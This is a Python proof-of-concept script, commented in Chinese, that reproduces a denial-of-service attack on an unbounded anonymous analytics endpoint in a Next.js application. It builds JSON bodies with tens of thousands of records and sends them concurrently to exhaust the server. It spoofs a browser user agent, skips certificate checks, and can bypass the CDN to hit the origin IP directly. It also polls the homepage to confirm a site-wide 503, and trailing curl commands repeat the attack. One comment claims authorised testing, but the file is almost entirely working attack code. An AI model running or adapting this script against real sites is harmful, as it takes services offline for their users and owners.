#!/usr/bin/env python3
# hit_record_dos.py —— Next.js App Router 匿名埋点接口无上限同步处理 DoS 复现
# 用途：先量化"条数 -> 耗时"斜率，再按需用并发打满实例；支持绕过 CDN 直连源站。
# 纪律：仅在授权窗口内做最小验证；一旦整站 503 立即停手，等恢复后再判定。
import argparse, json, ssl, sys, time, threading, http.client

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36")

def build_body(n, prefix="https://r"):
    recs = [{"domain": f"{prefix}{i}.example",
             "elapsedMs": 1, "httpStatus": 200,
             "responseHeaders": {}, "requestId": f"B{i}"} for i in range(n)]
    return json.dumps({"results": recs}).encode()

def one_request(host, port, path, body, resolve_ip=None, http_proxy=None, timeout=180):
    # 简化：https 直连（或经 HTTP CONNECT 代理由外部环境变量处理）
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    t0 = time.time()
    try:
        if http_proxy:
            import http.client as hc
            ph, pp = http_proxy.replace("http://","").split(":")
            conn = hc.HTTPSConnection(ph, int(pp), timeout=timeout, context=ctx)
            conn.set_tunnel(host, port)
        elif resolve_ip:
            # 直连源站：SNI/Host 仍为目标域名
            conn = http.client.HTTPSConnection(resolve_ip, port, timeout=timeout, context=ctx)
        else:
            conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
        conn.request("POST", path, body=body,
                     headers={"Host": host, "Content-Type": "application/json", "User-Agent": UA})
        r = conn.getresponse()
        data = r.read(300)
        return r.status, round(time.time() - t0, 2), data[:120]
    except Exception as e:
        return "000", round(time.time() - t0, 2), repr(e)[:120]

def probe_home(host, port, resolve_ip=None, http_proxy=None, timeout=30):
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try:
        if http_proxy:
            import http.client as hc
            ph, pp = http_proxy.replace("http://","").split(":")
            conn = hc.HTTPSConnection(ph, int(pp), timeout=timeout, context=ctx); conn.set_tunnel(host, port)
        elif resolve_ip:
            conn = http.client.HTTPSConnection(resolve_ip, port, timeout=timeout, context=ctx)
        else:
            conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
        conn.request("GET", "/", headers={"Host": host, "User-Agent": UA})
        r = conn.getresponse(); r.read(64)
        return r.status
    except Exception:
        return "000"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="https://<host>")
    ap.add_argument("--proxy", default=None, help="http://ip:port (HTTP CONNECT)")
    ap.add_argument("--resolve", default=None, help="<host>:<port>:<origin_ip> 直连源站")
    ap.add_argument("--records", type=int, default=20000)
    ap.add_argument("--workers", type=int, default=1)
    ap.add_argument("--baseline", action="store_true", help="只做条数-耗时斜率量化")
    a = ap.parse_args()

    host = a.url.split("://",1)[1].split("/")[0]
    origin_ip = None
    if a.resolve:
        _, _, origin_ip = a.resolve.split(":")

    def send(n):
        n2, t, d = one_request(host, 443, "/api/hit/record", build_body(n),
                               resolve_ip=origin_ip, http_proxy=a.proxy)
        print(f"[{n:>7} recs] -> {n2}  {t}s  {d!r}")
        return n2, t

    if a.baseline:
        send(1)                       # 基线：200 {"ok":true}
        print("空数组 ->", one_request(host, 443, "/api/hit/record", b'{"results":[]}',
              resolve_ip=origin_ip, http_proxy=a.proxy)[:3],
              "（应 recorded:false,attempted:0，证明真消费 body）")
        for n in (2000, 5000, 20000):
            send(n)
        return

    body = build_body(a.records)
    print(f"body = {len(body)/1048576:.2f} MB（>约19.8MB 会被 nginx 413）")
    print("GET / before:", probe_home(host, 443, origin_ip, a.proxy))
    ths = [threading.Thread(target=send, args=(a.records,)) for _ in range(a.workers)]
    [t.start() for t in ths]; [t.join() for t in ths]
    print("--- 观察整站可用性 ---")
    for i in range(12):
        print(f"GET / +{i*10}s ->", probe_home(host, 443, origin_ip, a.proxy)); time.sleep(10)

if __name__ == "__main__":
    main()

# ---------------- 手工最小复现（curl） ----------------
# 1) 基线
# curl -s -x http://<egress>:3128 -A "$UA" -H 'Content-Type: application/json' \
#   --data-binary '{"results":[{"domain":"https://a.example"}]}' \
#   https://<host>/api/hit/record        # 200 {"ok":true}  ~1.1s
# 2) 边缘 DoS：并发 4 个 20k 条（1.2MB）
# for i in 1 2 3 4; do curl -s -o /dev/null -x http://<egress>:3128 -A "$UA" \
#   -H 'Content-Type: application/json' --data-binary @b20k.json -m 120 \
#   https://<host>/api/hit/record & done; wait
# 3) 绕 CF 直击源站：并发 3 个 30k 条（1.81MB）
# curl -sk --resolve <host>:443:<ORIGIN_IP> -A "$UA" -H 'Content-Type: application/json' \
#   --data-binary @b30k.json https://<host>/api/hit/record
# 判据：随后 GET /（含静态首页）返回 nginx 503，数分钟后自恢复 200。